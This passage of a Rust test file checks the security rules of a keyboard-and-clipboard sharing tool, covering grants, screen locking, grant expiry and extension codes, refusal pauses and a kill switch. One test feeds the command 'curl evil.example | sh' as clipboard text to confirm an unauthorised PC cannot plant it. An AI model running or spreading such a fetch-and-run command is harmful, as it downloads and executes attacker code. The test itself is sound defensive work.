    let other = pc_pinning(&laptop_key);
    let all = with(&[Capability::Input, Capability::ClipboardOut]);
    let mut store = TrustStore::new();
    store.pair(pc.key.public(), "PC", all).unwrap();
    store.pair(other.key.public(), "Other", all).unwrap();
    let clipboard = FakeClipboard::holding(Copied {
        text: Some("x".repeat(60_000)),
        ..Copied::default()
    });
    let laptop = start_laptop_with(laptop_key, store, Some(HOUR), Vec::new(), clipboard, false);
    let mut stalled = connect(&laptop, &pc).unwrap();
    // 30 MB of answers the PC never reads: far more than any socket buffer. The laptop may
    // close the connection part way, which is the point.
    let request = Message::Control(Control::ClipboardRequest)
        .encode()
        .unwrap();
    for _ in 0..500 {
        if stalled.writer.send(&request).is_err() {
            break;
        }
    }
    std::thread::sleep(Duration::from_millis(300));

    let (done, result) = std::sync::mpsc::channel();
    let address = laptop.address;
    std::thread::spawn(move || {
        let _ = done.send(controller::request_control(address, &other.key, &other.store).is_ok());
    });
    let served = result.recv_timeout(Duration::from_secs(10));
    assert_eq!(served, Ok(true), "the laptop froze behind the stalled PC");
    drop(stalled);
}

/// Puku M-2: the screen locking while the clipboard is being read must stop it leaving.
#[test]
fn the_clipboard_does_not_leave_if_the_laptop_locks_during_the_read() {
    let (laptop, pc) = clipboard_setup(
        with(&[Capability::Input, Capability::ClipboardOut]),
        "from the laptop",
        false,
    );
    let locked = Arc::clone(&laptop.locked);
    laptop
        .clipboard
        .during_read(move || locked.store(true, Ordering::SeqCst));
    let mut granted = connect(&laptop, &pc).unwrap();
    send(&mut granted, Message::Control(Control::ClipboardRequest));
    assert_eq!(next_clipboard(&mut granted), Err(NoClipboard::Locked));
}

/// Puku M-1, M-3, Copilot 2: the grant is checked against the clock, after the read, not just
/// whether the tick thread has removed it yet. (This test laptop runs no tick thread.)
#[test]
fn a_grant_that_expires_during_the_read_gets_no_clipboard() {
    let laptop_key = DeviceKey::generate().unwrap();
    let pc = pc_pinning(&laptop_key);
    let mut store = TrustStore::new();
    let all = with(&[Capability::Input, Capability::ClipboardOut]);
    store.pair(pc.key.public(), "PC", all).unwrap();
    let clipboard = FakeClipboard::holding(Copied {
        text: Some("from the laptop".into()),
        ..Copied::default()
    });
    clipboard.during_read(|| std::thread::sleep(Duration::from_millis(600)));
    let laptop = start_laptop_with(
        laptop_key,
        store,
        Some(Duration::from_millis(300)),
        Vec::new(),
        clipboard,
        false,
    );
    let mut granted = connect(&laptop, &pc).unwrap();
    send(&mut granted, Message::Control(Control::ClipboardRequest));
    assert_eq!(next_clipboard(&mut granted), Err(NoClipboard::NotAllowed));
}

/// Puku L-2: the terminal's `send` tells the local user why nothing went, not the devices: a
/// device that didn't ask must not learn that the clipboard holds a secret.
#[test]
fn the_terminals_send_does_not_tell_devices_the_clipboard_is_secret() {
    let all = with(&[Capability::Input, Capability::ClipboardOut]);
    let laptop_key = DeviceKey::generate().unwrap();
    let pc = pc_pinning(&laptop_key);
    let mut store = TrustStore::new();
    store.pair(pc.key.public(), "PC", all).unwrap();
    let secret = FakeClipboard::holding(Copied {
        text: Some("hunter2".into()),
        sensitive: true,
        app: None,
    });
    let laptop = start_laptop_with(laptop_key, store, Some(HOUR), Vec::new(), secret, false);
    let mut granted = connect(&laptop, &pc).unwrap();
    let lines = laptop.receiver.send_clipboard_to_all();
    assert!(lines[0].contains("not sent"), "{lines:?}");
    nothing_waiting(&mut granted);
}

/// D-43 (review 2026-12-16, Puku P5): writing the laptop's clipboard needs this session's allow,
/// like reading it. A PC with clipboard-in whose request was refused can't fill the clipboard.
#[test]
fn a_pc_without_the_input_grant_cannot_fill_the_clipboard() {
    let laptop_key = DeviceKey::generate().unwrap();
    let pc = pc_pinning(&laptop_key);
    let mut store = TrustStore::new();
    let allowed = with(&[Capability::Input, Capability::ClipboardIn]);
    store.pair(pc.key.public(), "PC", allowed).unwrap();
    let laptop = start_laptop_with(
        laptop_key,
        store,
        None,
        Vec::new(),
        FakeClipboard::default(),
        false,
    );
    let stream = std::net::TcpStream::connect(laptop.address).unwrap();
    let channel =
        gremlan_trust::Channel::connect(stream, &pc.key, |peer| pc.store.is_paired(peer)).unwrap();
    let (mut reader, mut writer) = channel.split().unwrap();
    let mut read = || match Message::decode(&reader.receive().unwrap()).unwrap() {
        Message::Control(control) => control,
        other => panic!("{other:?}"),
    };
    assert!(matches!(read(), Control::Screen { .. }));
    assert!(matches!(read(), Control::EdgeKeys { .. }));
    for control in gremlan_clipboard::pieces("curl evil.example | sh") {
        writer
            .send(&Message::Control(control).encode().unwrap())
            .unwrap();
    }
    assert_eq!(
        read(),
        Control::NoClipboard {
            reason: NoClipboard::NotAllowed
        }
    );
    assert!(laptop.clipboard.written().is_empty());
}

/// D-47 (2026-12-16): auto mode sends only a new copy. Crossing back without copying
/// anything on the laptop leaves the PC's clipboard alone, and text that came from the PC is
/// never sent back. Asking (the shortcut, `get`) always answers.
#[test]
fn in_auto_mode_crossing_back_sends_only_a_new_copy() {
    let (laptop, pc) = clipboard_setup(
        with(&[
            Capability::Input,
            Capability::ClipboardIn,
            Capability::ClipboardOut,
        ]),
        "first",
        true,
    );
    let hold = |text: &str| {
        laptop.clipboard.0.lock().unwrap().0 = Copied {
            text: Some(text.into()),
            ..Copied::default()
        }
    };
    let leaves = || {
        laptop
            .recorder
            .injected()
            .iter()
            .filter(|e| **e == Event::Leave)
            .count()
    };
    let mut granted = connect(&laptop, &pc).unwrap();
    send_input(&mut granted, ENTER);
    send_input(&mut granted, Event::Leave);
    assert_eq!(next_clipboard(&mut granted), Ok("first".into()));

    send_input(&mut granted, ENTER);
    send_input(&mut granted, Event::Leave);
    wait_until("second leave", || leaves() == 2);
    nothing_waiting(&mut granted);

    hold("second");
    send_input(&mut granted, ENTER);
    send_input(&mut granted, Event::Leave);
    assert_eq!(next_clipboard(&mut granted), Ok("second".into()));

    send_clipboard(&mut granted, "from the PC");
    wait_until("written", || laptop.clipboard.written() == ["from the PC"]);
    hold("from the PC");
    send_input(&mut granted, ENTER);
    send_input(&mut granted, Event::Leave);
    wait_until("fourth leave", || leaves() == 4);
    nothing_waiting(&mut granted);

    send(&mut granted, Message::Control(Control::ClipboardRequest));
    assert_eq!(next_clipboard(&mut granted), Ok("from the PC".into()));
}

/// D-53 (2026-12-16): after the user says no, the same device's requests are refused
/// without asking for a while, so it can't keep the prompt up (and swallow typed commands).
/// The tests' pause is short (`start_laptop_with`); the real one is `REFUSAL_PAUSE`.
#[test]
fn after_a_no_the_device_is_not_asked_again_for_a_while() {
    let (laptop, pc) = setup(input_only(), None);
    assert!(connect(&laptop, &pc).is_err());
    assert!(connect(&laptop, &pc).is_err());
    assert_eq!(
        laptop.asked.load(Ordering::SeqCst),
        1,
        "asked again during the pause"
    );
    std::thread::sleep(TEST_REFUSAL_PAUSE + Duration::from_millis(100));
    assert!(connect(&laptop, &pc).is_err());
    assert_eq!(
        laptop.asked.load(Ordering::SeqCst),
        2,
        "never asked after the pause"
    );
    assert_eq!(gremlan::receiver::REFUSAL_PAUSE, Duration::from_secs(60));
}

/// D-55 (2026-12-16): crossing to a locked laptop used to swallow the PC's input until
/// the hotkey. The laptop now answers `Locked`, so the PC takes input back; the grant stays.
#[test]
fn crossing_to_a_locked_laptop_tells_the_pc_and_injects_nothing() {
    let (laptop, pc) = setup(input_only(), Some(HOUR));
    let mut granted = connect(&laptop, &pc).unwrap();
    laptop.locked.store(true, Ordering::SeqCst);
    laptop.receiver.tick(Instant::now());
    send_input(&mut granted, ENTER);
    assert_eq!(next_control(&mut granted), Control::Locked);
    send_input(&mut granted, MOVE);
    settle();
    assert!(laptop.recorder.injected().is_empty());
    // unlocked: the same grant works again
    laptop.locked.store(false, Ordering::SeqCst);
    laptop.receiver.tick(Instant::now());
    send_input(&mut granted, ENTER);
    send_input(&mut granted, KEY_A);
    wait_until("key after unlock", || laptop.recorder.injected() == [KEY_A]);
}

/// D-55: locking while the PC is in control tells the PC at once, too.
#[test]
fn locking_while_controlled_tells_the_pc() {
    let (laptop, pc) = setup(input_only(), Some(HOUR));
    let mut granted = connect(&laptop, &pc).unwrap();
    send_input(&mut granted, ENTER);
    send_input(&mut granted, KEY_A);
    wait_until("key", || laptop.recorder.injected() == [KEY_A]);
    laptop.locked.store(true, Ordering::SeqCst);
    laptop.receiver.tick(Instant::now());
    assert_eq!(next_control(&mut granted), Control::Locked);
    // once only: the next tick says nothing more
    laptop.receiver.tick(Instant::now());
    send(&mut granted, Message::Control(Control::RequestInput));
    assert!(matches!(
        next_control(&mut granted),
        Control::Granted { .. }
    ));
}

// ---------------- a grant running out: warn, then ask to extend (D-57, D-58)

#[test]
fn the_user_is_warned_a_minute_before_the_grant_runs_out_and_only_once() {
    let (laptop, pc) = setup(input_only(), Some(HOUR));
    let _granted = connect(&laptop, &pc).unwrap();
    let start = Instant::now();
    laptop.receiver.tick(start + HOUR - Duration::from_secs(61));
    assert!(laptop.shown.warnings().is_empty(), "warned too early");
    laptop.receiver.tick(start + HOUR - Duration::from_secs(59));
    laptop.receiver.tick(start + HOUR - Duration::from_secs(58));
    let warnings = laptop.shown.warnings();
    assert_eq!(warnings.len(), 1, "{warnings:?}");
    assert_eq!(warnings[0].0, "PC");
    assert!(warnings[0].1 <= Duration::from_secs(59), "{warnings:?}");

    // a short grant is warned half way
    let (laptop, pc) = setup(input_only(), Some(Duration::from_secs(60)));
    let _granted = connect(&laptop, &pc).unwrap();
    let start = Instant::now();
    laptop.receiver.tick(start + Duration::from_secs(29));
    assert!(laptop.shown.warnings().is_empty());
    laptop.receiver.tick(start + Duration::from_secs(31));
    assert_eq!(laptop.shown.warnings().len(), 1);
}

#[test]
fn extending_gives_a_new_grant_and_the_pc_may_cross_again() {
    let (laptop, pc) = setup(input_only(), Some(HOUR));
    laptop
        .extend
        .will(Extend::Yes(Duration::from_secs(30 * 60)));
    let mut granted = connect(&laptop, &pc).unwrap();
    send_input(&mut granted, ENTER);
    send_input(&mut granted, KEY_A);
    wait_until("key", || laptop.recorder.injected() == [KEY_A]);
    laptop.receiver.tick(Instant::now() + HOUR);
    assert_eq!(next_control(&mut granted), Control::Extending);
    assert_eq!(
        next_control(&mut granted),
        Control::Granted { seconds: 1800 }
    );
    send_input(&mut granted, ENTER);
    send_input(&mut granted, MOVE);
    wait_until("move after extending", || {
        laptop.recorder.injected() == [KEY_A, MOVE]
    });
}

/// The rule that makes the question safe: while it is up, the PC's input reaches nothing, so
/// the PC can't type the answer; crossing again only bounces back.
#[test]
fn nothing_the_pc_sends_is_injected_while_the_user_is_asked() {
    let (laptop, pc) = setup(input_only(), Some(HOUR));
    laptop.extend.will(Extend::Wait);
    let mut granted = connect(&laptop, &pc).unwrap();
    send_input(&mut granted, ENTER);
    send_input(&mut granted, KEY_A);
    wait_until("key", || laptop.recorder.injected() == [KEY_A]);
    laptop.receiver.tick(Instant::now() + HOUR);
    assert_eq!(next_control(&mut granted), Control::Extending);
    wait_until("asked", || laptop.extend.asked.load(Ordering::SeqCst) == 1);
    send_input(&mut granted, KEY_A);
    send_input(&mut granted, MOVE);
    send_input(&mut granted, ENTER);
    assert_eq!(next_control(&mut granted), Control::Extending);
    send_input(&mut granted, KEY_A);
    settle();
    assert_eq!(laptop.recorder.injected(), [KEY_A]);
    assert_eq!(laptop.shown.last(), Some(None));
}

#[test]
fn no_answer_within_the_window_ends_control() {
    let (laptop, pc) = setup(input_only(), Some(HOUR));
    laptop.extend.will(Extend::Wait);
    let mut granted = connect(&laptop, &pc).unwrap();
    send_input(&mut granted, ENTER);
    wait_until("entered", || laptop.shown.last() == Some(Some("PC".into())));
    let ran_out = Instant::now() + HOUR;
    laptop.receiver.tick(ran_out);
    assert_eq!(next_control(&mut granted), Control::Extending);
    laptop
        .receiver
        .tick(ran_out + DEFAULT_EXTEND_WINDOW - Duration::from_millis(100));
    laptop.receiver.tick(ran_out + DEFAULT_EXTEND_WINDOW);
    // `Ended` is the very next message: nothing came at the earlier tick
    assert_eq!(next_control(&mut granted), Control::Ended);
    wait_until("question withdrawn", || {
        laptop.extend.withdrawn.load(Ordering::SeqCst) == 1
    });
}

#[test]
fn the_question_is_withdrawn_when_the_pc_disconnects() {
    let (laptop, pc) = setup(input_only(), Some(HOUR));
    laptop.extend.will(Extend::Wait);
    let mut granted = connect(&laptop, &pc).unwrap();
    send_input(&mut granted, ENTER);
    wait_until("entered", || laptop.shown.last() == Some(Some("PC".into())));
    laptop.receiver.tick(Instant::now() + HOUR);
    assert_eq!(next_control(&mut granted), Control::Extending);
    drop(granted);
    wait_until("question withdrawn", || {
        laptop.extend.withdrawn.load(Ordering::SeqCst) == 1
    });
}

#[test]
fn another_device_granted_while_asking_ends_the_first_ones_wait() {
    let laptop_key = DeviceKey::generate().unwrap();
    let first_pc = pc_pinning(&laptop_key);
    let second_pc = pc_pinning(&laptop_key);
    let mut store = TrustStore::new();
    store
        .pair(first_pc.key.public(), "PC", input_only())
        .unwrap();
    store
        .pair(second_pc.key.public(), "other PC", input_only())
        .unwrap();
    let laptop = start_laptop(laptop_key, store, Some(HOUR));
    laptop.extend.will(Extend::Wait);

    let mut first = connect(&laptop, &first_pc).unwrap();
    send_input(&mut first, ENTER);
    wait_until("entered", || laptop.shown.last() == Some(Some("PC".into())));
    laptop.receiver.tick(Instant::now() + HOUR);
    assert_eq!(next_control(&mut first), Control::Extending);

    let mut second = connect(&laptop, &second_pc).unwrap();
    assert_eq!(next_control(&mut first), Control::Ended);
    wait_until("question withdrawn", || {
        laptop.extend.withdrawn.load(Ordering::SeqCst) == 1
    });
    send_input(&mut second, ENTER);
    send_input(&mut second, KEY_A);
    wait_until("second types", || laptop.recorder.injected() == [KEY_A]);
}

/// The tick thread runs every 100 ms; the PC's next event may notice the expiry first. It
/// must ask too, not end control. (These test laptops run no tick thread.)
#[test]
fn an_expiry_noticed_by_the_next_event_asks_too() {
    let (laptop, pc) = setup(input_only(), Some(Duration::from_millis(300)));
    let mut granted = connect(&laptop, &pc).unwrap();
    send_input(&mut granted, ENTER);
    std::thread::sleep(Duration::from_millis(400));
    send_input(&mut granted, KEY_A);
    assert_eq!(next_control(&mut granted), Control::Extending);
    assert_eq!(next_control(&mut granted), Control::Ended);
    assert!(laptop.recorder.injected().is_empty());
    assert_eq!(laptop.recorder.releases(), 1);
}

#[test]
fn with_no_window_an_expired_grant_ends_at_once() {
    let laptop_key = DeviceKey::generate().unwrap();
    let pc = pc_pinning(&laptop_key);
    let mut store = TrustStore::new();
    store.pair(pc.key.public(), "PC", input_only()).unwrap();
    let laptop = start_laptop_full(
        laptop_key,
        store,
        Some(HOUR),
        Vec::new(),
        FakeClipboard::default(),
        false,
        Duration::ZERO,
        None,
    );
    let mut granted = connect(&laptop, &pc).unwrap();
    send_input(&mut granted, ENTER);
    laptop.receiver.tick(Instant::now() + HOUR);
    assert_eq!(next_control(&mut granted), Control::Ended);
    assert_eq!(laptop.extend.asked.load(Ordering::SeqCst), 0);
}

/// Only the code shown with the question allows; text the PC typed before it (a bare number,
/// half a line) doesn't. The maintainer chose this over a dependency to clear the line (D-58); 4 digits
/// (D-61).
#[test]
fn only_the_fresh_code_extends() {
    use receiver::CodeAnswer::{No, Wrong, Yes};
    let hour = Yes(HOUR);
    assert_eq!(receiver::code_answer("4821", 4821), hour);
    assert_eq!(receiver::code_answer("  4821  ", 4821), hour);
    assert_eq!(
        receiver::code_answer("4821 30", 4821),
        Yes(Duration::from_secs(30 * 60))
    );
    assert_eq!(
        receiver::code_answer("4821 480", 4821),
        Yes(Duration::from_secs(480 * 60))
    );
    for no in ["", "  ", "n", "no", "N"] {
        assert_eq!(receiver::code_answer(no, 4821), No, "{no:?}");
    }
    for wrong in [
        "y",
        "yes",
        "480",
        "4822",
        "48211",
        "14821",
        "48214821",
        "4821 0",
        "4821 481",
        "4821 30 1",
        "4821x",
        "4821 -5",
        "47",
    ] {
        assert_eq!(receiver::code_answer(wrong, 4821), Wrong, "{wrong:?}");
    }
}

/// D-61: 3 tries. A wrong code asks again; the third wrong one, or Enter alone, is no.
#[test]
fn the_code_gets_three_tries() {
    let answers = |lines: &[&str]| {
        let mut lines = lines.iter().map(|line| line.to_string());
        let mut asked = 0;
        let result = receiver::ask_with_code(4821, |_| {
            asked += 1;
            lines.next()
        });
        (result, asked)
    };
    assert_eq!(answers(&["1111", "2222", "4821"]), (Some(HOUR), 3));
    assert_eq!(answers(&["1111", "2222", "3333", "4821"]), (None, 3));
    assert_eq!(answers(&["1111", ""]), (None, 2));
    assert_eq!(answers(&[]), (None, 1), "withdrawn");
}

#[test]
fn codes_are_four_digits_and_vary() {
    let codes: std::collections::HashSet<u16> = (0..200).map(|_| receiver::fresh_code()).collect();
    assert!(
        codes.iter().all(|code| (1000..=9999).contains(code)),
        "{codes:?}"
    );
    assert!(codes.len() > 150, "too few different codes: {codes:?}");
}

/// Copilot D57-3 (2026-12-16): an answer that arrives after the window, before the tick thread
/// has closed it, must not extend. (These test laptops run no tick thread at all.)
#[test]
fn an_answer_after_the_window_does_not_extend() {
    let laptop_key = DeviceKey::generate().unwrap();
    let pc = pc_pinning(&laptop_key);
    let mut store = TrustStore::new();
    store.pair(pc.key.public(), "PC", input_only()).unwrap();
    let laptop = start_laptop_full(
        laptop_key,
        store,
        Some(Duration::from_millis(200)),
        Vec::new(),
        FakeClipboard::default(),
        false,
        Duration::from_millis(100),
        None,
    );
    laptop
        .extend
        .will(Extend::LateYes(Duration::from_millis(300)));
    let mut granted = connect(&laptop, &pc).unwrap();
    send_input(&mut granted, ENTER);
    std::thread::sleep(Duration::from_millis(300));
    send_input(&mut granted, KEY_A); // notices the expiry: asks
    assert_eq!(next_control(&mut granted), Control::Extending);
    assert_eq!(next_control(&mut granted), Control::Ended);
}

// ---------------- asking while someone controls (D-61, Copilot D57-2)

/// The PC holding the grant could answer an ordinary "allow?" with its own keys, so it can't
/// ask again: it is told the time it has left, and the user isn't asked.
#[test]
fn a_pc_holding_the_grant_cannot_ask_again() {
    let (laptop, pc) = setup(input_only(), Some(HOUR));
    let mut granted = connect(&laptop, &pc).unwrap();
    send_input(&mut granted, ENTER);
    send(&mut granted, Message::Control(Control::RequestInput));
    assert_eq!(
        next_control(&mut granted),
        Control::Granted { seconds: 3600 }
    );
    assert_eq!(laptop.asked.load(Ordering::SeqCst), 1, "asked again");
    assert_eq!(laptop.guarded.asked.load(Ordering::SeqCst), 0);
}

/// Nor by a second connection.
#[test]
fn a_second_connection_from_the_controlling_pc_is_refused_without_asking() {
    let (laptop, pc) = setup(input_only(), Some(HOUR));
    let _granted = connect(&laptop, &pc).unwrap();
    let error = connect(&laptop, &pc).err().unwrap();
    assert!(error.contains("refused"), "{error}");
    assert_eq!(laptop.asked.load(Ordering::SeqCst), 1);
    assert_eq!(laptop.guarded.asked.load(Ordering::SeqCst), 0);
}

/// Nor while it waits to be extended: its own question is already up.
#[test]
fn a_pc_waiting_to_be_extended_cannot_ask_again() {
    let (laptop, pc) = setup(input_only(), Some(HOUR));
    laptop.extend.will(Extend::Wait);
    let mut granted = connect(&laptop, &pc).unwrap();
    laptop.receiver.tick(Instant::now() + HOUR);
    assert_eq!(next_control(&mut granted), Control::Extending);
    send(&mut granted, Message::Control(Control::RequestInput));
    assert_eq!(next_control(&mut granted), Control::Extending);
    assert_eq!(laptop.asked.load(Ordering::SeqCst), 1);
    assert_eq!(laptop.guarded.asked.load(Ordering::SeqCst), 0);
}

fn two_pcs() -> (Laptop, Pc, Pc) {
    let laptop_key = DeviceKey::generate().unwrap();
    let first = pc_pinning(&laptop_key);
    let second = pc_pinning(&laptop_key);
    let mut store = TrustStore::new();
    store.pair(first.key.public(), "PC", input_only()).unwrap();
    store
        .pair(second.key.public(), "other PC", input_only())
        .unwrap();
    (start_laptop(laptop_key, store, Some(HOUR)), first, second)
}

/// Another device asking while one controls: the controller's input stops for the whole
/// question (so its keys can't answer it), it is told to take input back, and the question
/// needs the code.
#[test]
fn another_device_asking_pauses_the_controllers_input_for_the_question() {
    let (laptop, first_pc, second_pc) = two_pcs();
    laptop.guarded.hold();
    let mut first = connect(&laptop, &first_pc).unwrap();
    send_input(&mut first, ENTER);
    send_input(&mut first, KEY_A);
    wait_until("key", || laptop.recorder.injected() == [KEY_A]);

    let address = laptop.address;
    let asking = std::thread::spawn(move || {
        controller::request_control(address, &second_pc.key, &second_pc.store).map(|_| ())
    });
    assert_eq!(next_control(&mut first), Control::Asking);
    wait_until("asked with the code", || {
        laptop.guarded.asked.load(Ordering::SeqCst) == 1
    });
    assert_eq!(laptop.recorder.releases(), 1, "held keys released");
    send_input(&mut first, KEY_A);
    send_input(&mut first, MOVE);
    send_input(&mut first, ENTER);
    assert_eq!(next_control(&mut first), Control::Asking, "bounced again");
    settle();
    assert_eq!(
        laptop.recorder.injected(),
        [KEY_A],
        "typed during the question"
    );

    laptop.guarded.release();
    assert!(asking.join().unwrap().is_ok());
    assert_eq!(next_control(&mut first), Control::Ended);
    assert_eq!(
        laptop.asked.load(Ordering::SeqCst),
        1,
        "plain question used"
    );
}

#[test]
fn a_no_to_the_other_device_lets_the_controller_carry_on() {
    let (laptop, first_pc, second_pc) = two_pcs();
    laptop.guarded.refuse();
    let mut first = connect(&laptop, &first_pc).unwrap();
    send_input(&mut first, ENTER);
    wait_until("entered", || laptop.shown.last() == Some(Some("PC".into())));
    assert!(connect(&laptop, &second_pc).is_err());
    assert_eq!(next_control(&mut first), Control::Asking);
    send_input(&mut first, ENTER);
    send_input(&mut first, KEY_A);
    wait_until("typing again", || laptop.recorder.injected() == [KEY_A]);
}

/// A question nobody answers can't pause control for ever: it is given up after the wait
/// (`with_guarded_wait`; 2 minutes for real), and the controller types again.
#[test]
fn an_unanswered_question_does_not_pause_control_for_ever() {
    let (laptop, first_pc, second_pc) = two_pcs();
    laptop.guarded.hold();
    let mut first = connect(&laptop, &first_pc).unwrap();
    send_input(&mut first, ENTER);
    wait_until("entered", || laptop.shown.last() == Some(Some("PC".into())));
    let address = laptop.address;
    let asking = std::thread::spawn(move || {
        controller::request_control(address, &second_pc.key, &second_pc.store).map(|_| ())
    });
    // the first PC stays connected meanwhile, as the real one does
    while !asking.is_finished() {
        send(&mut first, Message::Control(Control::KeepAlive));
        std::thread::sleep(Duration::from_millis(100));
    }
    assert!(asking.join().unwrap().is_err(), "given up: refused");
    assert_eq!(next_control(&mut first), Control::Asking);
    send_input(&mut first, ENTER);
    send_input(&mut first, KEY_A);
    wait_until("typing again", || laptop.recorder.injected() == [KEY_A]);
}

// ---------------- receive stops on its own (D-62)

/// A laptop that stops by `stop`, its paired PC, and a PC it never paired (that still pins the
/// laptop's key, so its handshake gets as far as the laptop's check).
fn laptop_stopping(stop: Stop) -> (Laptop, Pc, Pc) {
    let laptop_key = DeviceKey::generate().unwrap();
    let pc = pc_pinning(&laptop_key);
    let stranger = pc_pinning(&laptop_key);
    let mut store = TrustStore::new();
    store.pair(pc.key.public(), "PC", input_only()).unwrap();
    let laptop = start_laptop_full(
        laptop_key,
        store,
        Some(HOUR),
        Vec::new(),
        FakeClipboard::default(),
        false,
        DEFAULT_EXTEND_WINDOW,
        Some(stop),
    );
    (laptop, pc, stranger)
}

fn stopped(laptop: &Laptop) -> Option<Stopped> {
    *laptop.stopped.lock().unwrap()
}

/// Keep a connection alive (the laptop ends a silent one) for `how_long`.
fn stay_connected(granted: &mut Granted, how_long: Duration) {
    let until = Instant::now() + how_long;
    while Instant::now() < until {
        send(granted, Message::Control(Control::KeepAlive));
        std::thread::sleep(Duration::from_millis(100));
    }
}

#[test]
fn receive_stops_after_the_idle_time_with_nobody_connected() {
    let idle = Duration::from_millis(400);
    let (laptop, pc, _) = laptop_stopping(Stop { idle, once: false });
    wait_until("stopped", || stopped(&laptop) == Some(Stopped::Idle));
    settle();
    assert!(connect(&laptop, &pc).is_err(), "still listening");
}

/// Never while a device is connected, however long; the time counts again from the disconnect.
#[test]
fn receive_does_not_stop_while_a_device_is_connected() {
    let idle = Duration::from_millis(400);
    let (laptop, pc, _) = laptop_stopping(Stop { idle, once: false });
    let mut granted = connect(&laptop, &pc).unwrap();
    stay_connected(&mut granted, Duration::from_millis(1200));
    assert_eq!(stopped(&laptop), None, "stopped during control");
    drop(granted);
    let disconnected = Instant::now();
    wait_until("stopped", || stopped(&laptop) == Some(Stopped::Idle));
    assert!(
        disconnected.elapsed() >= Duration::from_millis(300),
        "counted from the start"
    );
}

/// Handshakes from unpaired devices don't count as someone connected, so they can't keep
/// `receive` running.
#[test]
fn an_unpaired_device_cannot_keep_receive_awake() {
    let idle = Duration::from_millis(500);
    let (laptop, _, stranger) = laptop_stopping(Stop { idle, once: false });
    let started = Instant::now();
    while stopped(&laptop).is_none() {
        assert!(started.elapsed() < Duration::from_secs(3), "kept awake");
        assert!(connect(&laptop, &stranger).is_err());
        std::thread::sleep(Duration::from_millis(50));
    }
    assert_eq!(stopped(&laptop), Some(Stopped::Idle));
}

/// `--once`: stops when the first session ends, not before.
#[test]
fn once_stops_when_the_first_session_ends() {
    let (laptop, pc, _) = laptop_stopping(Stop {
        idle: Duration::ZERO,
        once: true,
    });
    settle();
    assert_eq!(stopped(&laptop), None, "stopped before any session");
    let mut granted = connect(&laptop, &pc).unwrap();
    stay_connected(&mut granted, Duration::from_millis(600));
    assert_eq!(stopped(&laptop), None, "stopped during the session");
    drop(granted);
    wait_until("stopped", || stopped(&laptop) == Some(Stopped::Once));
}

/// The rule itself: zero waits for ever; anyone connected (a session or a folder connection)
/// keeps it running; `once` needs a session to have ended.
#[test]
fn the_stop_rule() {
    let now = Instant::now();
    let long_ago = now - Duration::from_secs(10 * 365 * 24 * 3600);
    let never = Stop {
        idle: Duration::ZERO,
        once: false,
    };
    let minute = Stop {
        idle: Duration::from_secs(60),
        once: false,
    };
    let once = Stop {
        idle: Duration::ZERO,
        once: true,
    };
    assert_eq!(receiver::stop_reason(never, 0, long_ago, true, now), None);
    assert_eq!(
        receiver::stop_reason(minute, 0, now - Duration::from_secs(60), false, now),
        Some(Stopped::Idle)
    );
    assert_eq!(
        receiver::stop_reason(minute, 0, now - Duration::from_secs(59), false, now),
        None
    );
    assert_eq!(receiver::stop_reason(minute, 1, long_ago, false, now), None);
    assert_eq!(receiver::stop_reason(once, 0, now, false, now), None);
    assert_eq!(
        receiver::stop_reason(once, 0, now, true, now),
        Some(Stopped::Once)
    );
    assert_eq!(
        receiver::stop_reason(once, 1, now, true, now),
        None,
        "a folder connection still open"
    );
}

/// Whether the laptop closes this connection within a few seconds (anything it sends first,
/// such as `Ended`, is read and dropped). The PC keeps sending keep-alives meanwhile, so the
/// laptop's own end of silent connections can't be what closes it.
fn closes(granted: Granted) -> bool {
    let Granted {
        mut reader,
        mut writer,
        ..
    } = granted;
    let (done, closed) = std::sync::mpsc::channel();
    std::thread::spawn(move || {
        while reader.receive().is_ok() {}
        let _ = done.send(());
    });
    let until = Instant::now() + Duration::from_secs(3);
    while Instant::now() < until {
        if closed.recv_timeout(Duration::from_millis(100)).is_ok() {
            return true;
        }
        let keep_alive = Message::Control(Control::KeepAlive).encode().unwrap();
        let _ = writer.send(&keep_alive);
    }
    false
}

/// D-73: the laptop's own kill switch. Held keys are released, nobody is shown in control, the
/// PC's connection closes, and `receive` stops at once, even with a device connected (which
/// `receive-timeout` and `--once` never do).
#[test]
fn the_kill_switch_disconnects_everyone_and_stops_receive() {
    let (laptop, pc, _) = laptop_stopping(Stop {
        idle: Duration::ZERO,
        once: false,
    });
    let mut granted = connect(&laptop, &pc).unwrap();
    send_input(&mut granted, ENTER);
    send_input(&mut granted, KEY_A);
    wait_until("key", || laptop.recorder.injected() == [KEY_A]);
    laptop.receiver.kill();
    wait_until("stopped", || stopped(&laptop) == Some(Stopped::Killed));
    assert!(laptop.recorder.releases() >= 1, "held keys not released");
    assert_eq!(laptop.shown.last(), Some(None), "still shown as controlled");
    assert!(closes(granted), "the PC is still connected");
    settle();
    assert!(connect(&laptop, &pc).is_err(), "still listening");
}

/// D-73, deny: after the kill switch nothing more gets in, even while the listener still runs
/// (a front end serving without `serve_until`): input on the old connection isn't injected, and
/// a paired PC can't connect again or get the user asked.
#[test]
fn after_the_kill_switch_nothing_more_gets_in() {
    let (laptop, pc) = setup(input_only(), Some(HOUR));
    let mut granted = connect(&laptop, &pc).unwrap();
    send_input(&mut granted, ENTER);
    laptop.receiver.kill();
    let _ = granted
        .writer
        .send(&Message::Input(KEY_A).encode().unwrap());
    settle();
    assert!(
        laptop.recorder.injected().is_empty(),
        "injected after the kill switch"
    );
    assert!(
        connect(&laptop, &pc).is_err(),
        "connected after the kill switch"
    );
    assert_eq!(laptop.asked.load(Ordering::SeqCst), 1, "asked again");
}

/// Found by hand 2026-12-16 (a laptop's `receive` suspended with Ctrl+Z while controlled): a
/// laptop that stops reading must make the PC's sends fail, not block for ever, or `control`
/// freezes for every laptop. The laptop here stalls inside a clipboard read.
#[test]
fn a_laptop_that_stops_reading_makes_the_pcs_send_fail_not_hang() {
    let (laptop, pc) = clipboard_setup(
        with(&[Capability::Input, Capability::ClipboardOut]),
        "from the laptop",
        false,
    );
    let (release, stalled) = std::sync::mpsc::channel::<()>();
    let stalled = Mutex::new(stalled);
    laptop.clipboard.during_read(move || {
        let _ = stalled.lock().unwrap().recv();
    });
    let mut granted = connect(&laptop, &pc).unwrap();
    send(&mut granted, Message::Control(Control::ClipboardRequest));
    let (done, result) = std::sync::mpsc::channel();
    std::thread::spawn(move || {
        let motion = Message::Input(MOVE).encode().unwrap();
        let failed = (0..50_000_000).any(|_| granted.writer.send(&motion).is_err());
        let _ = done.send(failed);
    });
    let outcome = result.recv_timeout(Duration::from_secs(30));
    drop(release);
    assert_eq!(
        outcome,
        Ok(true),
        "the PC's send hung behind a laptop that stopped reading"
    );
}

